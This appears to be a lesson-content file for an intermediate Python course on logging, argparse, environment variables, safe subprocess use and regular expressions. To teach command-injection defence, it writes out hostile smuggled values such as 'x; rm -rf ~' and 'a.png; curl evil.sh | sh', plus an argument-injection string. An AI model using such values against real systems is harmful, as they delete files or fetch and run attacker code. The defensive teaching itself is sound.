import type { Lesson } from "@/types/content";

const loggingCliAndSubprocess: Lesson = {
  slug: "logging-cli-and-subprocess",
  title: "Scripting Toolkit: logging, argparse, Environment Config, subprocess and re",
  level: "intermediate",
  minutes: 55,
  summary: "Turn scripts into dependable command-line tools: structured logging with per-module loggers and dictConfig, argument parsing with argparse subcommands, configuration from environment variables, safe external commands with subprocess.run, and text extraction with regular expressions.",
  objectives: [
    "Configure logging once at the entry point and log from modules with `logging.getLogger(__name__)`",
    "Use levels, handlers, formatters, lazy `%s` arguments and `logger.exception` correctly",
    "Build a command-line interface with `argparse`, including types, defaults, choices and subcommands",
    "Read configuration from `os.environ` with validation and sensible defaults",
    "Run external programs safely with `subprocess.run` and parse text with the `re` module",
  ],
  keyConcepts: ["Logger hierarchy", "getLogger(__name__)", "Handlers / formatters / levels", "dictConfig", "Lazy %-formatting", "logger.exception", "argparse subcommands", "os.environ", "subprocess.run(check=True)", "Shell injection", "re.compile / named groups", "fullmatch", "Raw strings"],

  what: `Most Python programs that are not web services are **command-line tools**: data migrations, ETL jobs, deploy helpers, cron jobs, evaluation scripts for an AI pipeline. This lesson covers the five standard-library modules that make them production-grade:

- **\`logging\`**: leveled, configurable diagnostic output that can go to the console, files or a log aggregator.
- **\`argparse\`**: declarative command-line parsing with automatic \`--help\`, type conversion and error messages.
- **\`os.environ\`**: the process environment, the standard place for configuration and secrets in containers and CI (12-factor style).
- **\`subprocess\`**: running other programs (\`git\`, \`ffmpeg\`, \`pg_dump\`) and capturing their output.
- **\`re\`**: regular expressions for validating and extracting structured pieces of text.`,

  why: `A script full of \`print()\` calls cannot be silenced in production or made more verbose during an incident; logging levels and handlers solve that without code changes. Hand-parsing \`sys.argv\` yields cryptic crashes on bad input, while \`argparse\` produces a usage message and exit code 2. Hard-coded credentials leak into Git; environment variables keep them out.

\`subprocess\` is where scripts get dangerous: building a shell command from user input with \`shell=True\` is a textbook **command injection** vulnerability, and ignoring return codes means a failed \`pg_dump\` silently produces an empty backup. Regular expressions, used precisely (anchored, compiled, with named groups), replace dozens of lines of fragile \`split\`/\`index\` code.`,

  how: `**logging**: every logger has a dotted name forming a hierarchy (\`app.db\` is a child of \`app\`, which is a child of the root logger). A call like \`log.info(...)\` checks the logger's effective level, creates a \`LogRecord\`, and passes it to the logger's handlers and then (by default) **propagates** it up to ancestors' handlers. Handlers (\`StreamHandler\`, \`FileHandler\`, \`RotatingFileHandler\`) decide *where* records go and formatters decide *what they look like*. Libraries only create loggers; the application configures handlers once.

**argparse** builds a parser from declared arguments, then \`parse_args()\` walks \`sys.argv[1:]\`, converts values with \`type=\`, applies defaults, and returns a \`Namespace\`. On error it prints usage to stderr and exits with status 2.

**subprocess.run** creates a child process directly (\`fork\`/\`exec\` or \`posix_spawn\` on POSIX, \`CreateProcess\` on Windows) with the argument list you give it, waits for it, and returns a \`CompletedProcess\` with \`returncode\`, \`stdout\`, \`stderr\`. No shell is involved unless you ask for one.

**re** compiles a pattern into a bytecode program for a backtracking regex engine; \`match\`, \`search\` and \`fullmatch\` run it and return a \`Match\` object with groups.`,

  subtopics: [
    {
      title: "Loggers, levels, handlers and formatters",
      body: `Levels in increasing severity: \`DEBUG\` (10), \`INFO\` (20), \`WARNING\` (30, the root default), \`ERROR\` (40), \`CRITICAL\` (50). In each module write \`log = logging.getLogger(__name__)\` so records carry the module path and can be tuned per package (\`logging.getLogger("sqlalchemy.engine").setLevel(logging.WARNING)\`).

Pass values as arguments, not pre-formatted strings: \`log.info("user %s logged in", user_id)\`. Formatting happens **lazily**, only if the record is actually emitted, and log aggregators can group messages by their template. Inside an \`except\` block, \`log.exception("...")\` logs at ERROR and appends the traceback (equivalent to \`log.error(..., exc_info=True)\`). \`extra={"order_id": 7}\` attaches custom attributes usable in formatters or JSON handlers.`,
    },
    {
      title: "Configuring logging once: basicConfig and dictConfig",
      body: `Configure at the **entry point only** (\`main()\` or the web framework's start-up), never at import time in a library. \`logging.basicConfig(level=..., format=...)\` adds one stream handler to the root logger and is enough for scripts; it does nothing if the root already has handlers unless you pass \`force=True\`.

For services use \`logging.config.dictConfig\` with a dict (often loaded from TOML/YAML): it declares formatters, handlers and per-logger levels in one place. Set \`"disable_existing_loggers": False\`, otherwise loggers created at import time (before configuration) are silenced. Libraries should add only a \`NullHandler\`, if anything.`,
    },
    {
      title: "argparse: positional, optional, types and subcommands",
      body: `\`add_argument("path")\` declares a positional; \`add_argument("-n", "--limit", type=int, default=10)\` an option. Useful parameters: \`type=\` (any callable, e.g. \`int\`, \`float\`, \`pathlib.Path\`), \`choices=\`, \`action="store_true"\`, \`nargs="+"\`, \`required=True\`, \`help=\`. Defaults appear in \`--help\` when you use \`formatter_class=argparse.ArgumentDefaultsHelpFormatter\`.

Subcommands (\`git commit\`, \`git push\` style) use \`sub = parser.add_subparsers(dest="command", required=True)\` and \`sub.add_parser("add")\`. A common pattern is \`set_defaults(func=handler)\` on each subparser and calling \`args.func(args)\`. Make \`main(argv: list[str] | None = None)\` accept argv so tests can call it directly. (Third-party Click and Typer build on similar ideas with decorators and type hints.)`,
    },
    {
      title: "Environment variables and configuration",
      body: `\`os.environ\` is a \`dict\`-like mapping of strings. \`os.environ["DATABASE_URL"]\` raises \`KeyError\` when missing (good for required secrets: fail fast at start-up); \`os.environ.get("PORT", "8000")\` supplies a default. Every value is a **string**, so convert and validate: \`int(...)\`, and parse booleans explicitly (\`"false"\` is a truthy non-empty string!).

Load configuration once into a frozen dataclass (or a Pydantic \`BaseSettings\`, covered in the FastAPI module) and pass it around, instead of reading \`os.environ\` all over the code base. Changing \`os.environ\` at runtime affects the current process and children started afterwards, never the parent shell.`,
    },
    {
      title: "subprocess.run safely",
      body: `\`subprocess.run(["git", "rev-parse", "HEAD"], capture_output=True, text=True, check=True, timeout=30)\`:

- Pass an **argument list**, not a string. Each element reaches the program verbatim; spaces and \`;\` in user data are harmless.
- \`check=True\` raises \`CalledProcessError\` on a non-zero exit code instead of silently continuing.
- \`capture_output=True\` collects stdout/stderr; \`text=True\` (plus \`encoding="utf-8"\` when it matters) decodes them to \`str\`.
- \`timeout=\` kills the child and raises \`TimeoutExpired\` if it hangs.
- **Never** use \`shell=True\` with untrusted input: \`f"convert {filename} out.png"\` with \`filename = "x; rm -rf ~"\` runs the attacker's command. If you truly need shell features, quote with \`shlex.quote\`, or better, do the piping in Python.

\`subprocess.Popen\` is the lower-level API for streaming output or interacting with a long-running child.`,
    },
    {
      title: "Regular expressions with re",
      body: `Write patterns as **raw strings** (\`r"\\d+"\`) so backslashes reach the regex engine untouched. \`re.compile\` once for patterns used repeatedly (the module also caches recent patterns). Key functions: \`search\` (anywhere), \`match\` (at the start), \`fullmatch\` (the whole string, ideal for validation), \`findall\`/\`finditer\` (all matches), \`sub\` (replace), \`split\`.

Use **named groups** \`(?P<year>\\d{4})\` and \`m.group("year")\` or \`m.groupdict()\` for readable extraction; \`(?:...)\` groups without capturing. Flags: \`re.IGNORECASE\`, \`re.MULTILINE\` (\`^\`/\`$\` per line), \`re.VERBOSE\` (whitespace and comments in the pattern). Quantifiers are greedy; add \`?\` for lazy (\`.*?\`). Do not use regex for nested formats such as HTML or JSON; use a parser.`,
      code: {
        language: "python",
        code: `import re

DATE = re.compile(r"(?P<year>\\d{4})-(?P<month>\\d{2})-(?P<day>\\d{2})")
m = DATE.search("released on 2025-03-01, patched later")
print(m.group("year"), m.groupdict())    # 2025 {'year': '2025', 'month': '03', 'day': '01'}
print(bool(DATE.fullmatch("2025-03-01x")))   # False
print(re.sub(r"\\s+", " ", "a   b\\t\\tc"))    # a b c`,
      },
    },
  ],

  syntax: {
    body: "A typical CLI entry point that wires all five modules together:",
    code: {
      language: "python",
      filename: "tool.py",
      code: `import argparse
import logging
import os
import re
import subprocess
import sys

log = logging.getLogger(__name__)
VERSION_TAG = re.compile(r"v(?P<major>\\d+)\\.(?P<minor>\\d+)\\.(?P<patch>\\d+)")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(prog="tool")
    parser.add_argument("-v", "--verbose", action="store_true")
    parser.add_argument("--repo", default=os.environ.get("TOOL_REPO", "."))
    args = parser.parse_args(argv)

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    )
    result = subprocess.run(
        ["git", "-C", args.repo, "describe", "--tags", "--abbrev=0"],
        capture_output=True, text=True, check=True, timeout=10,
    )
    m = VERSION_TAG.fullmatch(result.stdout.strip())
    if not m:
        log.error("unexpected tag %r", result.stdout.strip())
        return 1
    log.info("latest version %s.%s.%s", m["major"], m["minor"], m["patch"])
    return 0


if __name__ == "__main__":
    sys.exit(main())`,
    },
  },

  examples: [
    {
      id: "logging-basic",
      title: "Levels, lazy arguments and logger.exception",
      level: "basic",
      language: "python",
      filename: "/app/orders.py",
      code: `import logging

logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
log = logging.getLogger("orders")

log.debug("not shown: below INFO")
log.info("created order %s for %s", 42, "ada")
try:
    int("ten")
except ValueError:
    log.exception("could not parse quantity")
log.warning("stock low for %s", "SKU-1")`,
      expectedOutput: `INFO orders: created order 42 for ada
ERROR orders: could not parse quantity
Traceback (most recent call last):
  File "/app/orders.py", line 9, in <module>
    int("ten")
ValueError: invalid literal for int() with base 10: 'ten'
WARNING orders: stock low for SKU-1`,
      explanation: "The DEBUG record is discarded before its message is ever formatted, which is why `%s` arguments are cheaper than f-strings in hot paths. `log.exception` must be called inside an `except` block: it logs at ERROR and appends the active traceback. All output goes to **stderr** by default, keeping stdout clean for program results.",
    },
    {
      id: "argparse-subcommands",
      title: "An argparse CLI with types, choices and subcommands",
      level: "intermediate",
      language: "python",
      filename: "inv.py",
      code: `import argparse


def cmd_add(args: argparse.Namespace) -> None:
    print(f"adding {args.qty} x {args.sku} to {args.warehouse}")


def cmd_report(args: argparse.Namespace) -> None:
    print(f"report limited to {args.limit} rows")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(prog="inv", description="Inventory tool")
    parser.add_argument("-v", "--verbose", action="store_true")
    sub = parser.add_subparsers(dest="command", required=True)

    add = sub.add_parser("add", help="add stock")
    add.add_argument("sku")
    add.add_argument("qty", type=int)
    add.add_argument("--warehouse", default="main", choices=["main", "east"])
    add.set_defaults(func=cmd_add)

    report = sub.add_parser("report", help="print a report")
    report.add_argument("--limit", type=int, default=10)
    report.set_defaults(func=cmd_report)
    return parser


parser = build_parser()
args = parser.parse_args(["-v", "add", "A-1", "5", "--warehouse", "east"])
print(args.verbose, args.command, args.qty + 1)
args.func(args)
report_args = parser.parse_args(["report"])
report_args.func(report_args)
parser.parse_args(["add", "A-1", "five"])`,
      expectedOutput: `True add 6
adding 5 x A-1 to east
report limited to 10 rows
usage: inv add [-h] [--warehouse {main,east}] sku qty
inv add: error: argument qty: invalid int value: 'five'`,
      explanation: "`type=int` converted `\"5\"` to `5`. `set_defaults(func=...)` attaches the handler for each subcommand, so dispatch is one line. The last call shows argparse's error handling: it prints the subcommand usage and the error to stderr and exits the process with status 2; no traceback, no custom validation code. Passing an explicit list to `parse_args` is also how you test a CLI.",
    },
    {
      id: "env-config",
      title: "Typed configuration from environment variables",
      level: "intermediate",
      language: "python",
      code: `import os
from dataclasses import dataclass


def env_bool(name: str, default: bool = False) -> bool:
    raw = os.environ.get(name)
    if raw is None:
        return default
    value = raw.strip().lower()
    if value in {"1", "true", "yes", "on"}:
        return True
    if value in {"0", "false", "no", "off", ""}:
        return False
    raise ValueError(f"{name} must be a boolean, got {raw!r}")


@dataclass(frozen=True)
class Settings:
    database_url: str
    port: int = 8000
    debug: bool = False

    @classmethod
    def from_env(cls) -> "Settings":
        return cls(
            database_url=os.environ["DATABASE_URL"],          # required: KeyError if missing
            port=int(os.environ.get("PORT", "8000")),
            debug=env_bool("DEBUG"),
        )


os.environ.update({"DATABASE_URL": "postgresql://localhost/app", "DEBUG": "false"})
print(Settings.from_env())`,
      expectedOutput: `Settings(database_url='postgresql://localhost/app', port=8000, debug=False)`,
      explanation: "Environment values are always strings: `bool(\"false\")` would be `True`, hence the explicit parser. Reading everything once into a frozen dataclass validates configuration at start-up (a missing `DATABASE_URL` fails immediately, not on the first request) and makes settings easy to pass into functions and tests.",
    },
    {
      id: "subprocess-run",
      title: "Running a child process with check, capture and timeout",
      level: "advanced",
      language: "python",
      code: `import subprocess
import sys

result = subprocess.run(
    [sys.executable, "-c", "print('hi from child')"],
    capture_output=True, text=True, check=True, timeout=10,
)
print(result.returncode, result.stdout.strip())

try:
    subprocess.run([sys.executable, "-c", "import sys; sys.exit(3)"], check=True)
except subprocess.CalledProcessError as exc:
    print("failed with", exc.returncode)

user_input = "report.txt; echo INJECTED"
out = subprocess.run(["echo", user_input], capture_output=True, text=True, check=True)
print(out.stdout.strip())`,
      expectedOutput: `0 hi from child
failed with 3
report.txt; echo INJECTED`,
      explanation: "`sys.executable` runs the same interpreter as the parent, a portable way to launch Python children. `check=True` turns exit code 3 into an exception you cannot accidentally ignore. In the last call the hostile string is passed as **one argument** to `echo` (on a POSIX system), so `; echo INJECTED` is printed literally rather than executed. With `shell=True` and an f-string, the shell would have run the second command.",
    },
    {
      id: "re-log-parse",
      title: "Real-world: parsing access logs with a verbose, named-group regex",
      level: "real-world",
      language: "python",
      code: `import re
from collections import Counter

LINE = re.compile(
    r"""
    (?P<ip>\\d{1,3}(?:\\.\\d{1,3}){3})     # IPv4 address
    \\s-\\s\\[(?P<ts>[^\\]]+)\\]             # [timestamp]
    \\s"(?P<method>[A-Z]+)\\s(?P<path>\\S+)[^"]*"
    \\s(?P<status>\\d{3})
    """,
    re.VERBOSE,
)

lines = [
    '10.0.0.1 - [01/Mar/2025:10:00:00 +0000] "GET /api/orders HTTP/1.1" 200',
    '10.0.0.2 - [01/Mar/2025:10:00:01 +0000] "POST /api/pay HTTP/1.1" 502',
    'garbage line',
    '10.0.0.1 - [01/Mar/2025:10:00:02 +0000] "POST /api/pay HTTP/1.1" 502',
]

failures = Counter()
for line in lines:
    m = LINE.match(line)
    if m is None:
        print("skipped:", line)
        continue
    if m["status"].startswith("5"):
        failures[(m["method"], m["path"])] += 1

print(failures.most_common())`,
      expectedOutput: `skipped: garbage line
[(('POST', '/api/pay'), 2)]`,
      explanation: "`re.VERBOSE` ignores whitespace and `#` comments in the pattern, making a complex regex reviewable. Named groups are read with `m[\"status\"]`. The pattern is compiled once at module level and reused per line. Unparseable lines are reported instead of crashing the job, a common requirement for log processing.",
    },
  ],

  internals: `### How a log call flows

\`Logger.info(msg, *args)\` first checks \`isEnabledFor(INFO)\` (a cached comparison against the effective level, inherited from the nearest ancestor with a level set). Only then does it create a \`LogRecord\` (capturing the module, line number, thread, \`exc_info\`) and call \`handle()\`: logger-level filters run, then each handler's \`handle()\` applies the handler's own level and filters, acquires the handler's lock, and calls \`format()\` which finally computes \`msg % args\`. Then the record propagates to the parent logger unless \`propagate = False\`. This is why one record can be printed twice if you attach handlers to both a child and the root.

Handlers are thread-safe but writing is synchronous; in latency-sensitive services, \`QueueHandler\` + \`QueueListener\` move I/O to a background thread.

### argparse

Each \`add_argument\` creates an \`Action\` object. Parsing classifies every token as an option or positional, matches option prefixes (\`--verb\` works for \`--verbose\` unless \`allow_abbrev=False\`), and consumes positionals with a regex over the pattern of token types derived from \`nargs\`. \`ArgumentParser.error()\` prints usage and calls \`sys.exit(2)\`; since 3.9 you can pass \`exit_on_error=False\` to get an exception instead.

### subprocess and the environment

On POSIX, CPython uses \`posix_spawn\` or \`fork\` + \`exec\` (via \`_posixsubprocess\`), passing the argument list directly to \`execve\`, so no shell parsing happens. With \`shell=True\` the command becomes \`["/bin/sh", "-c", command]\`, which is exactly what enables injection. The child inherits a copy of \`os.environ\` (or the \`env=\` dict you pass). \`os.environ\` itself is a \`_Environ\` mapping that calls \`putenv\`/\`unsetenv\` on updates so children see changes.

### re

\`re\` compiles the pattern with \`sre_compile\` into opcodes executed by a C backtracking matcher (\`_sre\`). Backtracking means some patterns (nested quantifiers like \`(a+)+$\`) take exponential time on crafted input: **ReDoS**. Since 3.11, atomic groups \`(?>...)\` and possessive quantifiers (\`a++\`) let you prevent catastrophic backtracking. A small internal cache keeps recently used compiled patterns, but explicit \`re.compile\` documents intent and avoids cache lookups.`,

  mistakes: [
    {
      title: "Formatting log messages eagerly and losing the traceback",
      explanation: "f-strings in log calls are evaluated even when the level is disabled, and `log.error(str(exc))` drops the traceback that makes the error debuggable.",
      wrong: { language: "python", code: `try:
    charge(order)
except PaymentError as exc:
    log.error(f"payment failed: {exc}")        # no traceback, eager formatting` },
      right: { language: "python", code: `try:
    charge(order)
except PaymentError:
    log.exception("payment failed for order %s", order.id)` },
    },
    {
      title: "Configuring logging inside a library module",
      explanation: "Calling `basicConfig` or adding handlers at import time hijacks the application's configuration and causes duplicate lines. Libraries only call `getLogger(__name__)`; the application configures handlers once.",
      wrong: { language: "python", code: `# mylib/client.py
import logging
logging.basicConfig(level=logging.DEBUG)     # runs when anyone imports mylib
log = logging.getLogger("client")` },
      right: { language: "python", code: `# mylib/client.py
import logging
log = logging.getLogger(__name__)            # "mylib.client"; app decides output` },
    },
    {
      title: "shell=True with user input",
      explanation: "Interpolating untrusted values into a shell string allows command injection. Pass a list of arguments and leave the shell out.",
      wrong: { language: "python", code: `subprocess.run(f"tar czf backup.tgz {folder}", shell=True)   # folder = "x; rm -rf ~"` },
      right: { language: "python", code: `subprocess.run(["tar", "czf", "backup.tgz", folder], check=True)` },
    },
    {
      title: "Forgetting raw strings and anchors in regexes",
      explanation: "In a normal string `\"\\b\"` is a backspace character, so word-boundary patterns silently fail; and `re.match` only anchors the start, so validation accepts trailing junk. Use raw strings and `fullmatch`.",
      wrong: { language: "python", code: `if re.match("\\d{5}", zip_code):          # accepts "12345-oops"
    ...` },
      right: { language: "python", code: `if re.fullmatch(r"\\d{5}", zip_code):
    ...` },
    },
  ],

  bestPractices: [
    "Use `logging.getLogger(__name__)` in every module and configure handlers once at the entry point (`basicConfig` for scripts, `dictConfig` for services).",
    "Log with `%s` arguments, use `log.exception` inside `except` blocks, and never log secrets or full request bodies.",
    "Write `main(argv: list[str] | None = None) -> int` and finish with `sys.exit(main())` so the CLI is testable and returns proper exit codes.",
    "Read and validate environment configuration once at start-up into an immutable settings object; fail fast on missing required values.",
    "Call `subprocess.run` with an argument list, `check=True` and a `timeout`; never `shell=True` with untrusted data.",
    "Compile regexes with raw strings, prefer named groups and `fullmatch` for validation, and avoid nested quantifiers on untrusted input.",
  ],

  interview: [
    {
      question: "Why should a library call `logging.getLogger(__name__)` and never configure handlers?",
      answer: "Loggers form a dotted hierarchy, so `__name__` gives each module a logger the application can tune individually (e.g. silence `urllib3`). Handler configuration is a global, application-level decision: where logs go, format, level. If a library configures logging at import time it overrides or duplicates the application's choices. Libraries may add a `NullHandler` to their top-level logger to avoid 'no handler' warnings in old setups.",
      level: "intermediate",
    },
    {
      question: "What is wrong with `subprocess.run(f\"convert {name} out.png\", shell=True)` and how do you fix it?",
      answer: "With `shell=True` the string is interpreted by `/bin/sh`, so a filename such as `a.png; curl evil.sh | sh` executes arbitrary commands (command injection), and even benign names with spaces break. Fix: `subprocess.run([\"convert\", name, \"out.png\"], check=True, timeout=60)`. The arguments go directly to `execve` without shell parsing, `check=True` surfaces failures, and the timeout bounds hangs.",
      level: "intermediate",
    },
    {
      question: "What is the difference between `re.match`, `re.search` and `re.fullmatch`?",
      answer: "`match` only tries at the beginning of the string but may stop before the end; `search` scans for the first match anywhere; `fullmatch` succeeds only if the entire string matches. For input validation use `fullmatch` (or anchor with `\\A...\\Z`); `^...$` is subtly different because `$` also matches before a trailing newline.",
      level: "advanced",
    },
  ],

  exercises: [
    {
      kind: "self-check",
      id: "cli-wordcount",
      title: "A testable word-count CLI with logging",
      difficulty: "medium",
      language: "python",
      prompt: "Write `wc.py` with `main(argv: list[str] | None = None) -> int`. Usage: `wc.py FILE [FILE ...] [--top N] [-v]`. It prints the `N` (default 5) most common lowercase words across all files as `word count` lines. Words are runs of letters, digits or apostrophes. Missing files are logged with `log.error` and skipped; the exit code is 1 if any file was missing, else 0. `-v` enables DEBUG logs that report each file processed.",
      requirements: [
        "Use `argparse` with `nargs=\"+\"`, `type=pathlib.Path` and `type=int` for `--top`",
        "Use `logging.getLogger(__name__)` and configure logging only inside `main`",
        "Use a compiled regex with a raw string and `Counter`",
        "Results go to stdout, diagnostics to stderr (logging)",
      ],
      input: "a.txt contains \"The cat. the CAT, the end\"; run main([\"a.txt\", \"missing.txt\", \"--top\", \"2\"])",
      expectedOutput: "stdout:\nthe 3\ncat 2\nstderr: ERROR ... missing.txt not found\nreturn value: 1",
      hints: [
        "`WORD = re.compile(r\"[a-z0-9']+\")` and `WORD.findall(line.lower())`.",
        "`logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, force=True)`; `force=True` lets tests call `main` repeatedly.",
        "Catch `FileNotFoundError` around opening each file, log it, set a flag, continue.",
      ],
      checklist: [
        "The sample prints `the 3` and `cat 2` and returns 1",
        "`main([\"a.txt\"])` returns 0",
        "`main([])` exits with status 2 and a usage message (argparse)",
        "No logging configuration happens at import time",
        "Files are streamed line by line with `encoding=\"utf-8\"`",
      ],
      solution: `import argparse
import logging
import re
import sys
from collections import Counter
from pathlib import Path

log = logging.getLogger(__name__)
WORD = re.compile(r"[a-z0-9']+")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(prog="wc")
    parser.add_argument("files", nargs="+", type=Path)
    parser.add_argument("--top", type=int, default=5)
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args(argv)

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(levelname)s %(name)s: %(message)s",
        force=True,
    )

    counts: Counter[str] = Counter()
    missing = False
    for path in args.files:
        try:
            with open(path, encoding="utf-8") as f:
                for line in f:
                    counts.update(WORD.findall(line.lower()))
            log.debug("processed %s", path)
        except FileNotFoundError:
            log.error("%s not found", path)
            missing = True

    for word, n in counts.most_common(args.top):
        print(word, n)
    return 1 if missing else 0


if __name__ == "__main__":
    sys.exit(main())`,
      explanation: "Accepting `argv` lets tests drive the CLI without subprocesses. The regex extracts words regardless of punctuation, `Counter.update` adds a whole list at once, and the exit code communicates partial failure to shells and CI. Logging goes to stderr, so `python wc.py *.txt > counts.txt` captures only results.",
    },
    {
      kind: "self-check",
      id: "git-changed-files",
      title: "Safe subprocess wrapper: list changed Python files",
      difficulty: "hard",
      language: "python",
      prompt: "Write `changed_python_files(repo: Path, base: str = \"main\") -> list[str]` that runs `git -C <repo> diff --name-only <base>...HEAD`, returns the sorted `.py` paths, and raises a custom `GitError` (with the command's stderr) if git fails or takes longer than 15 seconds. `base` comes from user input, so it must be validated with a regex: only letters, digits, `.`, `_`, `/` and `-`, not starting with `-`.",
      requirements: [
        "Use `subprocess.run` with an argument list, `capture_output=True`, `text=True`, `timeout=15`",
        "Translate `CalledProcessError` and `TimeoutExpired` into `GitError` using `raise ... from exc`",
        "Validate `base` with `re.fullmatch` before running anything",
        "Log the command at DEBUG level with lazy formatting",
      ],
      input: "changed_python_files(Path(\".\"), \"--output=/tmp/x\")",
      expectedOutput: "ValueError: invalid branch name '--output=/tmp/x'",
      hints: [
        "A leading `-` would let a value be parsed by git as an option (argument injection), so reject it: `r\"[A-Za-z0-9._/][A-Za-z0-9._/-]*\"`.",
        "`exc.stderr` on `CalledProcessError` holds git's error text when `capture_output=True`.",
        "Filter with `line.endswith(\".py\")` over `result.stdout.splitlines()`.",
      ],
      checklist: [
        "`base=\"--output=/tmp/x\"` raises `ValueError` without starting a process",
        "A non-existent branch raises `GitError` whose message contains git's stderr, with `__cause__` set",
        "No call uses `shell=True`",
        "The result is sorted and contains only `.py` paths",
      ],
      solution: `import logging
import re
import subprocess
from pathlib import Path

log = logging.getLogger(__name__)
REF = re.compile(r"[A-Za-z0-9._/][A-Za-z0-9._/-]*")


class GitError(RuntimeError):
    pass


def changed_python_files(repo: Path, base: str = "main") -> list[str]:
    if not REF.fullmatch(base):
        raise ValueError(f"invalid branch name {base!r}")
    cmd = ["git", "-C", str(repo), "diff", "--name-only", f"{base}...HEAD"]
    log.debug("running %s", cmd)
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, check=True, timeout=15)
    except subprocess.CalledProcessError as exc:
        raise GitError(f"git failed ({exc.returncode}): {exc.stderr.strip()}") from exc
    except subprocess.TimeoutExpired as exc:
        raise GitError("git timed out after 15s") from exc
    return sorted(line for line in result.stdout.splitlines() if line.endswith(".py"))`,
      explanation: "An argument list prevents shell injection, but a value starting with `-` can still be interpreted by the *program* as an option (argument injection), so validating `base` with `fullmatch` closes that hole. Translating low-level errors into `GitError` with `from exc` gives callers one exception type while preserving the cause for debugging, and the timeout ensures a hung git process cannot block a CI job forever.",
    },
  ],

  quiz: [
    {
      id: "q-log-level",
      format: "single",
      category: "output",
      difficulty: "easy",
      prompt: "With no logging configuration at all, which of these calls produce output?",
      code: { language: "python", code: `import logging
log = logging.getLogger("app")
log.debug("a")
log.info("b")
log.warning("c")
log.error("d")` },
      options: ["a, b, c, d", "b, c, d", "c, d", "Nothing"],
      answer: 2,
      explanation: "The root logger's default level is WARNING, and Python's 'last resort' handler prints WARNING and above to stderr when no handlers are configured.",
    },
    {
      id: "q-lazy-log",
      format: "boolean",
      category: "concept",
      difficulty: "medium",
      prompt: "`log.debug(\"rows: %s\", expensive_repr(rows))` avoids calling `expensive_repr` when DEBUG is disabled.",
      answer: false,
      explanation: "Lazy formatting only defers the `%` substitution. Arguments are evaluated before the call. Guard truly expensive work with `if log.isEnabledFor(logging.DEBUG):`.",
    },
    {
      id: "q-shell-true",
      format: "single",
      category: "bug",
      difficulty: "medium",
      prompt: "Which call is safe when `name` comes from an HTTP request?",
      options: [
        "`subprocess.run(f\"ls {name}\", shell=True)`",
        "`subprocess.run([\"ls\", \"--\", name], check=True)`",
        "`os.system(\"ls \" + name)`",
        "`subprocess.run(\"ls \" + name, shell=True, check=True)`",
      ],
      answer: 1,
      explanation: "Only the list form avoids the shell; the `--` additionally stops `ls` from treating a name that starts with `-` as an option.",
    },
    {
      id: "q-environ-bool",
      format: "single",
      category: "output",
      difficulty: "easy",
      prompt: "With `DEBUG=false` in the environment, what does `bool(os.environ.get(\"DEBUG\"))` return?",
      options: ["False", "True", "None", "It raises ValueError"],
      answer: 1,
      explanation: "Environment values are strings, and any non-empty string, including `\"false\"`, is truthy. Parse booleans explicitly.",
    },
    {
      id: "q-fullmatch",
      format: "single",
      category: "output",
      difficulty: "medium",
      prompt: "What does this print?",
      code: { language: "python", code: `import re
p = r"\\d{3}"
print(bool(re.match(p, "1234")), bool(re.fullmatch(p, "1234")), bool(re.search(p, "ab123")))` },
      options: ["True True True", "True False True", "False False True", "True False False"],
      answer: 1,
      explanation: "`match` succeeds on the first three digits, `fullmatch` requires the whole string (4 digits fail), `search` finds `123` anywhere.",
    },
    {
      id: "q-argparse-exit",
      format: "text",
      category: "concept",
      difficulty: "medium",
      prompt: "Which exit status does an `argparse` program use when the command-line arguments are invalid?",
      accepted: ["2"],
      explanation: "`ArgumentParser.error()` prints the usage and message to stderr and calls `sys.exit(2)`, the conventional status for command-line usage errors.",
    },
  ],

  recap: [
    "Log through `logging.getLogger(__name__)`; configure once at the entry point with `basicConfig` or `dictConfig`; use `%s` arguments and `log.exception` in handlers.",
    "`argparse` gives typed arguments, defaults, choices, subcommands, `--help` and exit status 2 on bad input; make `main(argv)` testable.",
    "Environment variables are strings: read, convert and validate them once into an immutable settings object, failing fast on missing values.",
    "`subprocess.run([...], check=True, capture_output=True, text=True, timeout=...)` is the safe default; never combine `shell=True` with untrusted input.",
    "Use raw-string, compiled regexes with named groups; `fullmatch` validates, `search` finds, `VERBOSE` documents.",
  ],

  flashcards: [
    { id: "fc-getlogger", kind: "syntax", front: "Module-level logger idiom", back: "`log = logging.getLogger(__name__)`" },
    { id: "fc-log-exception", kind: "concept", front: "What does `log.exception(msg)` do?", back: "Logs `msg` at ERROR level and appends the current exception's traceback; call it inside `except`." },
    { id: "fc-subprocess", kind: "interview", front: "Safe defaults for `subprocess.run`", back: "Argument list, `check=True`, `capture_output=True`, `text=True`, `timeout=...`, no `shell=True`." },
    { id: "fc-raw-string", kind: "mistake", front: "Why write regexes as `r\"...\"`?", back: "So backslashes reach the regex engine unchanged (`\"\\b\"` is a backspace, `r\"\\b\"` a word boundary)." },
    { id: "fc-env", kind: "definition", front: "`os.environ`", back: "A string-to-string mapping of the process environment; changes affect this process and children started later." },
  ],

  references: [
    { label: "Python docs: Logging HOWTO", url: "https://docs.python.org/3/howto/logging.html" },
    { label: "Python docs: logging.config (dictConfig)", url: "https://docs.python.org/3/library/logging.config.html" },
    { label: "Python docs: argparse tutorial", url: "https://docs.python.org/3/howto/argparse.html" },
    { label: "Python docs: subprocess", url: "https://docs.python.org/3/library/subprocess.html" },
    { label: "Python docs: Security considerations for subprocess", url: "https://docs.python.org/3/library/subprocess.html#security-considerations" },
    { label: "Python docs: re", url: "https://docs.python.org/3/library/re.html" },
    { label: "Python docs: Regular expression HOWTO", url: "https://docs.python.org/3/howto/regex.html" },
    { label: "Python docs: os.environ", url: "https://docs.python.org/3/library/os.html#os.environ" },
  ],
};

export default loggingCliAndSubprocess;
